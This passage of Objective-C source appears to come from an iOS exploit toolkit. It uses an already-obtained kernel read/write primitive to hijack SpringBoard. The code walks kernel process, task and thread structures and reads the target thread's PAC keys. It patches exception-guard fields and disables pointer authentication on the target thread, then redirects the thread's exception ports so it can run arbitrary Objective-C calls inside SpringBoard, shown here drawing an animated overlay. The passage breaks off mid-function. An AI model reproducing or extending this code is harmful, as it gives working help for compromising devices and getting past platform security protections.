    uint64_t pathString = 0, image = 0;
    if (!RCDuoRemoteMessage(signer, targetThread, targetOriginalOptions,
            exceptionPort, pending, pendingActive, objcMsgSend, stringClass,
            "stringWithUTF8String:", 1, buffer, 0, 0, 0, &pathString,
            logger, error)) return NO;
    if (pathString && !RCDuoRemoteMessage(
            signer, targetThread, targetOriginalOptions, exceptionPort,
            pending, pendingActive, objcMsgSend, imageClass,
            "imageWithContentsOfFile:", 1, pathString, 0, 0, 0, &image,
            logger, error)) return NO;
    if (!image) {
        uint64_t star = 0, configuration = 0;
        if (!RCDuoRemoteMessage(signer, targetThread, targetOriginalOptions,
                exceptionPort, pending, pendingActive, objcMsgSend,
                stringClass, "stringWithUTF8String:", 1,
                buffer + offsetStar, 0, 0, 0, &star, logger, error)) return NO;
        if (configurationClass) {
            arguments[0] = 100;
            arguments[1] = 0;
            if (!RCDuoRemoteDispatch(signer, targetThread,
                    targetOriginalOptions, exceptionPort, pending,
                    pendingActive, difftimeFn, arguments, 2, NULL, 0, NULL,
                    logger, error, @"symbol-size") ||
                !RCDuoRemoteMessage(signer, targetThread,
                    targetOriginalOptions, exceptionPort, pending,
                    pendingActive, objcMsgSend, configurationClass,
                    "configurationWithPointSize:", 0, 0, 0, 0, 0,
                    &configuration, logger, error)) return NO;
        }
        if (!RCDuoRemoteMessage(signer, targetThread, targetOriginalOptions,
                exceptionPort, pending, pendingActive, objcMsgSend,
                imageClass, configuration ?
                    "systemImageNamed:withConfiguration:" :
                    "systemImageNamed:", configuration ? 2 : 1,
                star, configuration, 0, 0, &image, logger, error)) return NO;
    }
    if (!image) return NO;
    uint64_t cgImage = 0;
    if (!RCDuoRemoteMessage(signer, targetThread, targetOriginalOptions,
            exceptionPort, pending, pendingActive, objcMsgSend, image,
            "CGImage", 0, 0, 0, 0, 0, &cgImage, logger, error)) return NO;
    if (cgImage) {
        arguments[0] = 2;
        arguments[1] = 0;
        if (!RCDuoRemoteDispatch(signer, targetThread, targetOriginalOptions,
                exceptionPort, pending, pendingActive, difftimeFn, arguments,
                2, NULL, 0, NULL, logger, error, @"image-scale")) return NO;
        uint64_t scaled = 0;
        if (!RCDuoRemoteMessage(signer, targetThread, targetOriginalOptions,
                exceptionPort, pending, pendingActive, objcMsgSend,
                imageClass, "imageWithCGImage:scale:orientation:", 2,
                cgImage, 0, 0, 0, &scaled, logger, error)) return NO;
        if (scaled) image = scaled;
    }
    uint64_t imageView = 0, layer = 0;
    if (!RCDuoRemoteMessage(signer, targetThread, targetOriginalOptions,
            exceptionPort, pending, pendingActive, objcMsgSend,
            imageViewClass, "alloc", 0, 0, 0, 0, 0, &imageView, logger,
            error) ||
        !RCDuoRemoteMessage(signer, targetThread, targetOriginalOptions,
            exceptionPort, pending, pendingActive, objcMsgSend, imageView,
            "initWithImage:", 1, image, 0, 0, 0, &imageView, logger,
            error) || !imageView ||
        !RCDuoRemoteMessage(signer, targetThread, targetOriginalOptions,
            exceptionPort, pending, pendingActive, objcMsgSend, window,
            "addSubview:", 1, imageView, 0, 0, 0, NULL, logger, error) ||
        !RCDuoRemoteMessage(signer, targetThread, targetOriginalOptions,
            exceptionPort, pending, pendingActive, objcMsgSend, imageView,
            "layer", 0, 0, 0, 0, 0, &layer, logger, error)) return NO;

    uint64_t keyX = 0, keyY = 0, animationX = 0;
    uint64_t number50 = 0, number325 = 0;
    if (!RCDuoRemoteMessage(signer, targetThread, targetOriginalOptions,
            exceptionPort, pending, pendingActive, objcMsgSend, stringClass,
            "stringWithUTF8String:", 1, buffer + offsetKeyX, 0, 0, 0,
            &keyX, logger, error) ||
        !RCDuoRemoteMessage(signer, targetThread, targetOriginalOptions,
            exceptionPort, pending, pendingActive, objcMsgSend, stringClass,
            "stringWithUTF8String:", 1, buffer + offsetKeyY, 0, 0, 0,
            &keyY, logger, error) ||
        !RCDuoRemoteMessage(signer, targetThread, targetOriginalOptions,
            exceptionPort, pending, pendingActive, objcMsgSend,
            animationClass, "animationWithKeyPath:", 1, keyX, 0, 0, 0,
            &animationX, logger, error) ||
        !RCDuoRemoteMessage(signer, targetThread, targetOriginalOptions,
            exceptionPort, pending, pendingActive, objcMsgSend, numberClass,
            "numberWithInt:", 1, 50, 0, 0, 0, &number50, logger, error))
        return NO;
    if (animationX && number50 && !RCDuoRemoteMessage(
            signer, targetThread, targetOriginalOptions, exceptionPort,
            pending, pendingActive, objcMsgSend, animationX,
            "setFromValue:", 1, number50, 0, 0, 0, NULL, logger, error))
        return NO;
    if (!RCDuoRemoteMessage(signer, targetThread, targetOriginalOptions,
            exceptionPort, pending, pendingActive, objcMsgSend, numberClass,
            "numberWithInt:", 1, 325, 0, 0, 0, &number325, logger, error))
        return NO;

    if (!RCDuoRemotePhasePause(signer, targetThread, targetOriginalOptions,
            exceptionPort, pending, pendingActive,
            RCDuoOverlayPhasePauseSeconds, difftimeFn, runLoopFn,
            runLoopMode, logger, error, @"phase-2")) return NO;
    if (progress) progress(3);

    if (animationX && number325 && !RCDuoRemoteMessage(
            signer, targetThread, targetOriginalOptions, exceptionPort,
            pending, pendingActive, objcMsgSend, animationX, "setToValue:",
            1, number325, 0, 0, 0, NULL, logger, error)) return NO;
    arguments[0] = buffer + offsetDurationX;
    if (!RCDuoRemoteDispatch(signer, targetThread, targetOriginalOptions,
            exceptionPort, pending, pendingActive, atofFn, arguments, 1,
            NULL, 0, NULL, logger, error, @"duration-x") ||
        (animationX && !RCDuoRemoteMessage(signer, targetThread,
            targetOriginalOptions, exceptionPort, pending, pendingActive,
            objcMsgSend, animationX, "setDuration:", 0, 0, 0, 0, 0, NULL,
            logger, error))) return NO;
    arguments[0] = 1000000000;
    arguments[1] = 0;
    if (!RCDuoRemoteDispatch(signer, targetThread, targetOriginalOptions,
            exceptionPort, pending, pendingActive, difftimeFn, arguments, 2,
            NULL, 0, NULL, logger, error, @"repeat-duration-x") ||
        (animationX && !RCDuoRemoteMessage(signer, targetThread,
            targetOriginalOptions, exceptionPort, pending, pendingActive,
            objcMsgSend, animationX, "setRepeatDuration:", 0, 0, 0, 0, 0,
            NULL, logger, error)) ||
        (animationX && !RCDuoRemoteMessage(signer, targetThread,
            targetOriginalOptions, exceptionPort, pending, pendingActive,
            objcMsgSend, animationX, "setAutoreverses:", 1, 1, 0, 0, 0,
            NULL, logger, error))) return NO;

    uint64_t timing = 0;
    if (timingClass && linearName && !RCDuoRemoteMessage(
            signer, targetThread, targetOriginalOptions, exceptionPort,
            pending, pendingActive, objcMsgSend, timingClass,
            "functionWithName:", 1, linearName, 0, 0, 0, &timing, logger,
            error)) return NO;
    if (animationX && timing && !RCDuoRemoteMessage(
            signer, targetThread, targetOriginalOptions, exceptionPort,
            pending, pendingActive, objcMsgSend, animationX,
            "setTimingFunction:", 1, timing, 0, 0, 0, NULL, logger,
            error)) return NO;

    /* The remaining phase performs enough exception round trips to exceed
     * SpringBoard's watchdog window on a busy device. Service its main run
     * loop once here while the overlay is still hidden. */
    if (!RCDuoRemotePhasePause(signer, targetThread, targetOriginalOptions,
            exceptionPort, pending, pendingActive, 1, difftimeFn, runLoopFn,
            runLoopMode, logger, error, @"phase-3-checkin")) return NO;

    uint64_t keyBX = 0, keyBY = 0, animationY = 0, number617 = 0;
    if (!RCDuoRemoteMessage(signer, targetThread, targetOriginalOptions,
            exceptionPort, pending, pendingActive, objcMsgSend, stringClass,
            "stringWithUTF8String:", 1, buffer + offsetKeyBX, 0, 0, 0,
            &keyBX, logger, error) ||
        !RCDuoRemoteMessage(signer, targetThread, targetOriginalOptions,
            exceptionPort, pending, pendingActive, objcMsgSend,
            animationClass, "animationWithKeyPath:", 1, keyY, 0, 0, 0,
            &animationY, logger, error)) return NO;
    if (animationY && number50 && !RCDuoRemoteMessage(
            signer, targetThread, targetOriginalOptions, exceptionPort,
            pending, pendingActive, objcMsgSend, animationY,
            "setFromValue:", 1, number50, 0, 0, 0, NULL, logger, error))
        return NO;
    if (!RCDuoRemoteMessage(signer, targetThread, targetOriginalOptions,
            exceptionPort, pending, pendingActive, objcMsgSend, numberClass,
            "numberWithInt:", 1, 617, 0, 0, 0, &number617, logger, error))
        return NO;
    if (animationY && number617 && !RCDuoRemoteMessage(
            signer, targetThread, targetOriginalOptions, exceptionPort,
            pending, pendingActive, objcMsgSend, animationY, "setToValue:",
            1, number617, 0, 0, 0, NULL, logger, error)) return NO;
    arguments[0] = buffer + offsetDurationY;
    if (!RCDuoRemoteDispatch(signer, targetThread, targetOriginalOptions,
            exceptionPort, pending, pendingActive, atofFn, arguments, 1,
            NULL, 0, NULL, logger, error, @"duration-y") ||
        (animationY && !RCDuoRemoteMessage(signer, targetThread,
            targetOriginalOptions, exceptionPort, pending, pendingActive,
            objcMsgSend, animationY, "setDuration:", 0, 0, 0, 0, 0, NULL,
            logger, error))) return NO;
    arguments[0] = 1000000000;
    arguments[1] = 0;
    if (!RCDuoRemoteDispatch(signer, targetThread, targetOriginalOptions,
            exceptionPort, pending, pendingActive, difftimeFn, arguments, 2,
            NULL, 0, NULL, logger, error, @"repeat-duration-y") ||
        (animationY && !RCDuoRemoteMessage(signer, targetThread,
            targetOriginalOptions, exceptionPort, pending, pendingActive,
            objcMsgSend, animationY, "setRepeatDuration:", 0, 0, 0, 0, 0,
            NULL, logger, error)) ||
        (animationY && !RCDuoRemoteMessage(signer, targetThread,
            targetOriginalOptions, exceptionPort, pending, pendingActive,
            objcMsgSend, animationY, "setAutoreverses:", 1, 1, 0, 0, 0,
            NULL, logger, error))) return NO;
    if (animationY && timing && !RCDuoRemoteMessage(
            signer, targetThread, targetOriginalOptions, exceptionPort,
            pending, pendingActive, objcMsgSend, animationY,
            "setTimingFunction:", 1, timing, 0, 0, 0, NULL, logger,
            error)) return NO;
    if (!RCDuoRemoteMessage(signer, targetThread, targetOriginalOptions,
            exceptionPort, pending, pendingActive, objcMsgSend, stringClass,
            "stringWithUTF8String:", 1, buffer + offsetKeyBY, 0, 0, 0,
            &keyBY, logger, error)) return NO;
    if (layer && animationX && keyBX && !RCDuoRemoteMessage(
            signer, targetThread, targetOriginalOptions, exceptionPort,
            pending, pendingActive, objcMsgSend, layer,
            "addAnimation:forKey:", 2, animationX, keyBX, 0, 0, NULL,
            logger, error)) return NO;
    if (layer && animationY && keyBY && !RCDuoRemoteMessage(
            signer, targetThread, targetOriginalOptions, exceptionPort,
            pending, pendingActive, objcMsgSend, layer,
            "addAnimation:forKey:", 2, animationY, keyBY, 0, 0, NULL,
            logger, error)) return NO;
    if (!RCDuoRemoteMessage(signer, targetThread, targetOriginalOptions,
            exceptionPort, pending, pendingActive, objcMsgSend, window,
            "setHidden:", 1, 0, 0, 0, 0, NULL, logger, error)) return NO;
    /* Do not enter another nested SpringBoard run loop after unhiding the
     * window.  Restore the captured outer main-loop state immediately; that
     * loop performs the normal CoreAnimation commit without keeping the
     * watchdog dependency on this app alive. */
    RCLog(logger,
        @"RC DUO CALL overlay=PASS window=0x%016llx image_view=0x%016llx restore=outer-run-loop",
        window, imageView);
    return YES;
}

struct EagleTerminusDuoScopedContext {
    RCDuoPACSigner *signer;
    uint64_t targetThread;
    uint64_t targetOriginalOptions;
    mach_port_t exceptionPort;
    RCDuoExceptionMessage *pending;
    BOOL *pendingActive;
    krw_log_block_t logger;
    pid_t pid;
    uint64_t trojanBase;
    uint64_t trojanMem;
    uint64_t stageBuffer;
    size_t stageCapacity;
    uint64_t mallocFn;
    uint64_t freeFn;
    uint64_t memsetFn;
    uint64_t memcpyFn;
    uint64_t setjmpFn;
    uint64_t atomicAdd64Fn;
};

static BOOL EagleTerminusRunScopedBridge(
    RCDuoPACSigner *signer,
    uint64_t targetThread,
    uint64_t targetOriginalOptions,
    mach_port_t exceptionPort,
    RCDuoExceptionMessage *pending,
    BOOL *pendingActive,
    pid_t pid,
    EagleTerminusDuoScopedHandler handler,
    krw_log_block_t logger,
    NSError **error);

static BOOL RCRunDuoRemoteCallInternal(BOOL runOverlay,
                                       EagleTerminusDuoScopedHandler scopedHandler,
                                       BOOL *cleanupUncertainOut,
                                       void (^progress)(NSInteger),
                                       pid_t *remotePID, krw_log_block_t logger,
                                       NSError **error) {
    if (cleanupUncertainOut) *cleanupUncertainOut = NO;
    if (!krw_duo_remotecall_milestone_is_supported()) {
        if (error) *error = RCError(1,
            @"RemoteCall milestone requires an exact supported x1 build");
        return NO;
    }
    // An arm64 slice can execute PACIA as a no-op on this device. Reject it
    // before touching the target, even if a future carrier clears the gate.
    if (!krw_duo_pac_self_test(NULL, error)) return NO;
    if (!krw_is_ready()) {
        if (error) *error = RCError(2, @"KRW is not initialized");
        return NO;
    }
    KRWInfo info = krw_info();
    // Run 49 proved the complete queued handoff with a foreground worker on
    // owned threads. The capability bit describes the controller's local
    // carrier and remains unset. Require the authenticated live worker here
    // so every read, write, and quiesce in this call uses that carrier.
    if (!gRCDuoWorkerIO || gRCDuoWorkerIO->fd < 0 ||
        gRCDuoWorkerIO->pendingScriptSequence ||
        gRCDuoWorkerIO->slide != info.kernelSlide ||
        gRCDuoWorkerIO->base != info.kernelBase) {
        if (error) *error = RCError(68,
            @"Duo RemoteCall requires an authenticated worker I/O session on this boot");
        return NO;
    }
    if (!(info.capabilities & KRWCapabilityArbitraryMappedRead) ||
        !(info.capabilities & KRWCapabilityArbitraryMappedWrite)) {
        if (error) *error = RCError(3, @"mapped kernel read/write unavailable");
        return NO;
    }

    const KRWDuoRemoteCallOffsets *o = &kKRWDuoRemoteCallOffsetsCurrent;
    NSError *operationError = nil;
    mach_port_t selfThreadMach = MACH_PORT_NULL;
    mach_port_t dummyThreadMach = MACH_PORT_NULL;
    mach_port_t exceptionPort = MACH_PORT_NULL;
    uint64_t selfProc = 0, selfTask = 0, selfThread = 0;
    uint64_t targetProc = 0, targetTask = 0, targetThread = 0, targetTro = 0;
    uint64_t targetListHead = 0, targetPrev = 0;
    uint32_t targetCtid = 0;
    uint32_t selfSharedCacheSlide = 0, targetSharedCacheSlide = 0;
    uint64_t dummyThread = 0, dummyTro = 0;
    uint64_t targetRopKey = 0, targetJopKey = 0;
    uint64_t targetOriginalOptions = 0;
    uint64_t targetOriginalMachineFlagsWord = 0;
    uint64_t originalActionsPointer = 0;
    uint64_t originalGuardWord = 0;
    uint64_t originalMachInfo = 0, originalCode = 0, originalASTWord = 0;
    uint64_t guardWordAddress = 0, deliverGuardWord = 0;
    uint64_t machInfoAddress = 0, codeAddress = 0, astWordAddress = 0;
    uint64_t guardCode = 0, machInfo = RCOSReasonGuard;
    uint64_t astBit = 0, astWord = 0;
    BOOL actionsMayBeInstalled = NO;
    BOOL dummyMutexSafe = YES;
    BOOL guardPatched = NO, guardFieldsPatched = NO;
    BOOL injectionPatched = NO;
    BOOL readSessionOpen = NO, postWakeRestored = NO;
    BOOL firstExceptionReceived = NO, firstExceptionReplied = NO;
    BOOL returnExceptionReceived = NO, returnExceptionReplied = NO;
    BOOL targetParked = NO;
    BOOL postTargetQuiesced = NO;
    BOOL targetNoPtrauthEnabled = NO;
    RCDuoPACSigner pacSigner;
    RCInitializePACSigner(&pacSigner);
    RCDuoExceptionMessage firstException = {0};
    RCDuoExceptionMessage returnException = {0};
    BOOL success = NO;

    gRCProcFindLogger = logger;
    RCLog(logger, @"RC DUO BEGIN slide=0x%016llx", info.kernelSlide);
    if (runOverlay && progress) progress(0);
    pid_t springBoardPID = RCTargetPIDFromArguments();
    if (!RCReadSessionBegin(&operationError,
                            @"remote-call discovery")) goto cleanup;
    readSessionOpen = YES;
    if (!RCResolveProcByPID(getpid(), info.kernelSlide, &selfProc,
                            &operationError)) goto cleanup;
    if (springBoardPID > 1) {
        if (!RCResolveProcByPID(springBoardPID, info.kernelSlide,
                                &targetProc, &operationError)) goto cleanup;
    } else if (!RCResolveProcByName("SpringBoard", info.kernelSlide,
                                    &targetProc, &springBoardPID,
                                    &operationError)) {
        goto cleanup;
    }
    selfTask = selfProc + o->proc_task;
    targetTask = targetProc + o->proc_task;
    if (!RCRead32(selfTask + o->task_shared_region_slide,
                  &selfSharedCacheSlide, &operationError,
                  @"remote-call self shared-cache slide") ||
        !RCRead32(targetTask + o->task_shared_region_slide,
                  &targetSharedCacheSlide, &operationError,
                  @"remote-call target shared-cache slide")) {
        goto cleanup;
    }
    RCLog(logger,
        @"RC DUO TASKS selfProc=0x%016llx targetProc=0x%016llx selfTask=0x%016llx targetTask=0x%016llx",
        (unsigned long long)selfProc, (unsigned long long)targetProc,
        (unsigned long long)selfTask, (unsigned long long)targetTask);
    selfThreadMach = mach_thread_self();
    if (!MACH_PORT_VALID(selfThreadMach) ||
        !RCResolvePortKobject(selfTask, selfThreadMach, &selfThread,
                              &operationError)) goto cleanup;

    if (RCTargetPIDFromArguments() <= 1) {
        char targetName[17] = {0};
        if (!RCRead(targetProc + o->proc_name, targetName, sizeof(targetName) - 1,
                    &operationError, @"SpringBoard proc name") ||
            strcmp(targetName, "SpringBoard") != 0) {
            if (!operationError) operationError = RCError(40,
                @"kernel PID hash did not resolve SpringBoard");
            goto cleanup;
        }
    }
    targetListHead = targetTask + o->task_threads;
    if (!RCReadPointer(targetListHead, &targetThread,
                       &operationError, @"SpringBoard first thread")) {
        goto cleanup;
    }
    /* thread offsets are the 24A94425 table -0x10; see offsets header. */
    if (!RCReadPointer(targetThread + o->thread_t_tro, &targetTro,
                       &operationError, @"SpringBoard thread_ro") ||
        !RCReadPointer(targetThread + o->thread_task_threads + 8,
                       &targetPrev, &operationError,
                       @"SpringBoard first-thread predecessor") ||
        !RCRead32(targetThread + o->thread_ctid, &targetCtid,
                  &operationError, @"SpringBoard first-thread ctid")) {
        goto cleanup;
    }
    RCLog(logger,
        @"RC DUO THREADS targetThread=0x%016llx targetTro=0x%016llx targetPrev=0x%016llx targetCtid=%u task_threads_off=0x%x t_tro_off=0x%x",
        (unsigned long long)targetThread, (unsigned long long)targetTro,
        (unsigned long long)targetPrev, targetCtid,
        o->thread_task_threads, o->thread_t_tro);
    RCDiscoverThreadROTaskOffset(targetTro, targetTask);
    uint64_t troOwner = 0, troTask = 0;
    if (!RCReadPointer(targetTro + o->thread_ro_owner, &troOwner,
                       &operationError, @"thread_ro owner") ||
        !RCReadPointer(targetTro + o->thread_ro_task, &troTask,
                       &operationError, @"thread_ro task") ||
        !RCRead64(targetTro + o->thread_ro_exc_actions,
                  &originalActionsPointer, &operationError,
                  @"thread_ro exception actions") ||
        !RCRead64(targetThread + o->thread_rop_pid, &targetRopKey,
                  &operationError, @"target ROP key") ||
        !RCRead64(targetThread + o->thread_jop_pid, &targetJopKey,
                  &operationError, @"target JOP key") ||
        !RCRead64(targetThread + o->thread_options, &targetOriginalOptions,
                  &operationError, @"target original thread options") ||
        !RCRead64(targetThread + o->thread_machine_flags,
                  &targetOriginalMachineFlagsWord, &operationError,
                  @"target original machine flags") ||
        troOwner != targetThread || troTask != targetTask ||
        targetPrev != targetListHead || targetCtid == 0) {
        if (!operationError) operationError = RCError(41,
            @"SpringBoard head-thread snapshot did not match");
        goto cleanup;
    }
    if (originalActionsPointer != 0 &&
        !(targetOriginalMachineFlagsWord &
          RCArmMachineThreadDisableUserJOP)) {
        operationError = RCError(59,
            @"target thread had unrecognized pre-existing exception actions");
        goto cleanup;
    }
    if (originalActionsPointer != 0) {
        /* A previous RemoteCall process may have exited after restoring the
         * thread but before its null-port TRO rotation completed. The
         * persistent x1 state-mode bit is the provenance marker that lets the
         * next launch safely replace that stale action through XNU. */
        RCLog(logger,
            @"RC DUO HANDLER stale_action=0x%016llx provenance=no-ptrauth replacing=1",
            originalActionsPointer);
    }
    if ((targetRopKey | targetJopKey) == 0) {
        operationError = RCError(60, @"target PAC keys were both zero");
        goto cleanup;
    }
    if (targetOriginalOptions & RCThreadInMachException) {
        operationError = RCError(109,
            @"target thread was already handling a Mach exception");
        goto cleanup;
    }

    // Snapshot and validate every value needed to arm the guard before the
    // TRO handoff.  After the helper returns, the slow carrier performs only
    // writes to the task/thread objects and never dereferences the captured
    // threads_ro allocation until the target is parked on our exception port.
    guardWordAddress = targetTask + (o->task_exc_guard & ~7U);
    machInfoAddress = targetThread + o->thread_mach_exc_os_reason;
    codeAddress = targetThread + o->thread_mach_exc_code;
    astWordAddress = targetThread + (o->thread_ast & ~7U);
    if (!RCRead64(guardWordAddress, &originalGuardWord, &operationError,
                  @"task_exc_guard qword") ||
        !RCRead64(machInfoAddress, &originalMachInfo, &operationError,
                  @"thread mach_exc info") ||
        !RCRead64(codeAddress, &originalCode, &operationError,
                  @"thread mach_exc code") ||
        !RCRead64(astWordAddress, &originalASTWord, &operationError,
                  @"thread AST qword")) goto cleanup;
    unsigned guardShift = (o->task_exc_guard & 7U) * 8U;
    uint32_t guard = (uint32_t)(originalGuardWord >> guardShift);
    if (guard & 0xffff0000U) {
        operationError = RCError(44, @"task_exc_guard high bits were nonzero");
        goto cleanup;
    }
    uint32_t deliverGuard =
        (guard & ~(TASK_EXC_GUARD_MP_CORPSE | TASK_EXC_GUARD_MP_FATAL)) |
        TASK_EXC_GUARD_MP_DELIVER;
    uint64_t guardMask = UINT64_C(0xffffffff) << guardShift;
    deliverGuardWord = (originalGuardWord & ~guardMask) |
        ((uint64_t)deliverGuard << guardShift);
    guardCode = ((uint64_t)GUARD_TYPE_MACH_PORT << 61) |
        ((uint64_t)kGUARD_EXC_INVALID_RIGHT << 32) | UINT64_C(0xf503);
    unsigned astShift = (o->thread_ast & 7U) * 8U;
    astBit = (uint64_t)RCASTGuard << astShift;
    astWord = originalASTWord | astBit;
    if (originalASTWord & astBit) {
        operationError = RCError(63,
            @"target thread already carried AST_GUARD");
        goto cleanup;
    }
    if (machInfo <= originalMachInfo || guardCode <= originalCode) {
        operationError = RCError(67,
            @"guard exception fields were not monotonic on H18");
        goto cleanup;
    }
    RCLog(logger,
        @"RC DUO TARGET pid=%d proc=0x%016llx task=0x%016llx thread=0x%016llx tro=0x%016llx ctid=0x%x list=head-oldest",
        springBoardPID, targetProc, targetTask, targetThread, targetTro,
        targetCtid);

    exceptionPort = RCCreateExceptionPort(&operationError);
    if (!MACH_PORT_VALID(exceptionPort)) goto cleanup;
    // Resolving each candidate costs several restored ANE reads. One live
    // candidate is enough now that the blocked helper stack uses an exact
    // retarget store rather than H18's unsigned max carrier.
    enum { RCDummyCandidateCount = 1 };
    mach_port_t candidateMach[RCDummyCandidateCount] = {0};
    uint64_t candidateThread[RCDummyCandidateCount] = {0};
    uint64_t candidateTro[RCDummyCandidateCount] = {0};
    kern_return_t kr = KERN_FAILURE;
    int selectedCandidate = -1;
    for (unsigned candidate = 0; candidate < RCDummyCandidateCount;
         ++candidate) {
        NSError *candidateError = nil;
        kr = thread_create(mach_task_self(), &candidateMach[candidate]);
        BOOL resolved = kr == KERN_SUCCESS &&
            RCResolvePortKobject(selfTask, candidateMach[candidate],
                                 &candidateThread[candidate],
                                 &candidateError) &&
            RCReadPointer(candidateThread[candidate] + o->thread_t_tro,
                          &candidateTro[candidate],
                          &candidateError, @"dummy thread_ro");
        if (resolved) {
            selectedCandidate = (int)candidate;
            break;
        }
        if (!resolved && candidateError) operationError = candidateError;
    }
    if (selectedCandidate >= 0) {
        dummyThreadMach = candidateMach[selectedCandidate];
        dummyThread = candidateThread[selectedCandidate];
        dummyTro = candidateTro[selectedCandidate];
        RCLog(logger,
            @"RC DUO DUMMY candidate=%d/%d tro=0x%016llx target=0x%016llx ordering=exact-no-order",
            selectedCandidate + 1, RCDummyCandidateCount, dummyTro, targetTro);
    }
    for (unsigned candidate = 0; candidate < RCDummyCandidateCount;
         ++candidate) {
        if ((int)candidate == selectedCandidate ||
            !MACH_PORT_VALID(candidateMach[candidate])) continue;
        thread_terminate(candidateMach[candidate]);
        mach_port_deallocate(mach_task_self(), candidateMach[candidate]);
    }
    if (!MACH_PORT_VALID(dummyThreadMach)) {
        if (!operationError) operationError = RCError(42,
            @"dummy thread could not be resolved for the TRO dance");
        goto cleanup;
    }

    void *getpidSymbol = dlsym(RTLD_DEFAULT, "getpid");
    if (!getpidSymbol) {
        operationError = RCError(45, @"dlsym(getpid) failed");
        goto cleanup;
    }
    intptr_t getpidSlide = 0;
    if (!RCDyldSlideForAddress(getpidSymbol, &getpidSlide) ||
        getpidSlide < 0 || (uint64_t)getpidSlide > UINT32_MAX ||
        (uint32_t)getpidSlide != selfSharedCacheSlide) {
        operationError = RCError(45, [NSString stringWithFormat:
            @"local shared-cache slide mismatch: dyld=0x%llx task=0x%x",
            (uint64_t)getpidSlide, selfSharedCacheSlide]);
        goto cleanup;
    }
    if (!RCPreparePACSigner(selfTask, targetRopKey, targetJopKey,
                            &pacSigner, &operationError)) {
        goto cleanup;
    }
    pacSigner.localSharedCacheSlide = selfSharedCacheSlide;
    pacSigner.targetSharedCacheSlide = targetSharedCacheSlide;
    uint64_t targetGetpid = 0;
    if (!RCDuoTranslateSharedCacheAddress(
            &pacSigner, (uint64_t)(uintptr_t)getpidSymbol, YES,
            &targetGetpid, &operationError, @"getpid")) goto cleanup;
    RCLog(logger,
          @"RC DUO PAC prepared thread=0x%016llx cooperative=1 self_slide=0x%08x target_slide=0x%08x target_getpid=0x%016llx",
          pacSigner.kernelThread, selfSharedCacheSlide,
          targetSharedCacheSlide, targetGetpid);
    if ([NSProcessInfo.processInfo.arguments
            containsObject:@"--rc-worker-getpid-preflight"]) {
        uint64_t signedPC = 0, signedLR = 0;
        if (!RCExecutePACSigner(&pacSigner,
                targetGetpid,
                UINT64_C(0x7481000000000000),
                UINT64_C(0x401), UINT64_C(0x77d3000000000000),
                &signedPC, &signedLR, &operationError)) goto cleanup;
        RCLog(logger,
              @"RC DUO TARGET_PREFLIGHT pass=1 signed_pc=0x%016llx signed_lr=0x%016llx springboard_mutated=0",
              signedPC, signedLR);
        success = YES;
        goto cleanup;
    }

    /* ForceQuit's session model disables cross-task pointer authentication
     * before the first exception. On this exact arm64e.x1 kernel, both state
     * conversion directions test thread+0x100 bit 0 and emit/accept a
     * canonical ARM_THREAD_STATE64 with NO_PTRAUTH. That makes the original
     * exception snapshot replayable and avoids forging a kernel-signed PC.
     * Keep the bit for this SpringBoard thread's lifetime so another launch
     * on the same boot can use the same proven state mode. */
    if (!RCDuoEnableNoPtrauthThreadState(
            targetThread, targetOriginalMachineFlagsWord,
            logger, &operationError)) goto cleanup;
    targetNoPtrauthEnabled = YES;

    // Cyanide clears MP_FATAL/MP_CORPSE before it arms any thread, so this is
    // intentionally an exact (potentially decreasing) update. Preserve the
    // neighboring task field and mutate SpringBoard only after the signer,
    // dummy thread, and exception port are all prepared.
    guardPatched = YES;
    if (!RCWrite64(guardWordAddress, deliverGuardWord, &operationError,
                   @"task_exc_guard delivery")) goto cleanup;
    uint64_t guardReadback = 0;
    if (!RCRead64(guardWordAddress, &guardReadback, &operationError,
                  @"task_exc_guard delivery readback") ||
        guardReadback != deliverGuardWord) {
        if (!operationError) operationError = RCError(66,
            [NSString stringWithFormat:
                @"task_exc_guard readback mismatch: got=0x%016llx expected=0x%016llx",
                guardReadback, deliverGuardWord]);
        goto cleanup;
    }
    RCLog(logger,
        @"RC DUO GUARD address=0x%016llx original=0x%016llx deliver=0x%016llx",
        guardWordAddress, originalGuardWord, deliverGuardWord);

    // Prepare and verify every target-thread field before the TRO swap.  Once
    // exception actions are installed the old threads_ro allocation may be
    // retired, so no slow read is allowed between helper completion and AST.
    RCLog(logger,
        @"RC DUO SNAPSHOT info=0x%016llx code=0x%016llx ast=0x%016llx guard=0x%016llx",
        originalMachInfo, originalCode, originalASTWord, originalGuardWord);
    uint64_t armedMachInfo = 0, armedCode = 0;
    BOOL injectOK = NO;
    for (unsigned attempt = 0; attempt < 3 && !injectOK; ++attempt) {
        if (!RCWriteMonotonicMax64(machInfoAddress, machInfo, &operationError,
                       @"thread mach_exc guard type")) goto cleanup;
        guardFieldsPatched = YES;
        if (!RCWriteMonotonicMax64(codeAddress, guardCode, &operationError,
                       @"thread mach_exc guard code")) goto cleanup;
        if (!RCRead64(machInfoAddress, &armedMachInfo, &operationError,
                      @"thread mach_exc guard type readback") ||
            !RCRead64(codeAddress, &armedCode, &operationError,
                      @"thread mach_exc guard code readback")) {
            goto cleanup;
        }
        injectOK = armedMachInfo == machInfo && armedCode == guardCode;
        if (!injectOK) {
            RCLog(logger,
                  @"RC DUO INJECT retry attempt=%u info=0x%016llx/0x%016llx code=0x%016llx/0x%016llx",
                  attempt, armedMachInfo, machInfo, armedCode, guardCode);
            usleep(20000);
        }
    }
    if (!injectOK) {
        operationError = RCError(64, [NSString stringWithFormat:
            @"thread guard-field readback mismatch: info=0x%016llx/0x%016llx code=0x%016llx/0x%016llx",
            armedMachInfo, machInfo, armedCode, guardCode]);
        goto cleanup;
    }
    RCLog(logger,
        @"RC DUO INJECT fields_ready=1 info=0x%016llx code=0x%016llx",
        armedMachInfo, armedCode);

    if (!RCReadSessionEnd(&operationError,
                          @"remote-call discovery")) goto cleanup;
    readSessionOpen = NO;

    // In particular, drain the model that read targetTro+exc_actions before
    // thread_set_exception_ports can retire that threads_ro allocation.
    if (!RCQuiesceTransport(180000, logger, &operationError, @"pre-tro")) {
        goto cleanup;
    }

    exception_mask_t masks = EXC_MASK_GUARD | EXC_MASK_BAD_ACCESS |
        EXC_MASK_BAD_INSTRUCTION | EXC_MASK_BREAKPOINT | EXC_MASK_ARITHMETIC;
    RCDuoTROPostWakePlan postWake = {
        .triggerAddress = astWordAddress,
        .triggerValue = astWord,
        .restoreAddress = { machInfoAddress, codeAddress },
        .restoreValue = { originalMachInfo, originalCode },
    };
    if (!RCSetExceptionPortWithTRODance(
            selfTask, targetTask, targetThread,
            targetTro,
            targetCtid,
            dummyThreadMach, dummyThread, dummyTro, masks, exceptionPort,
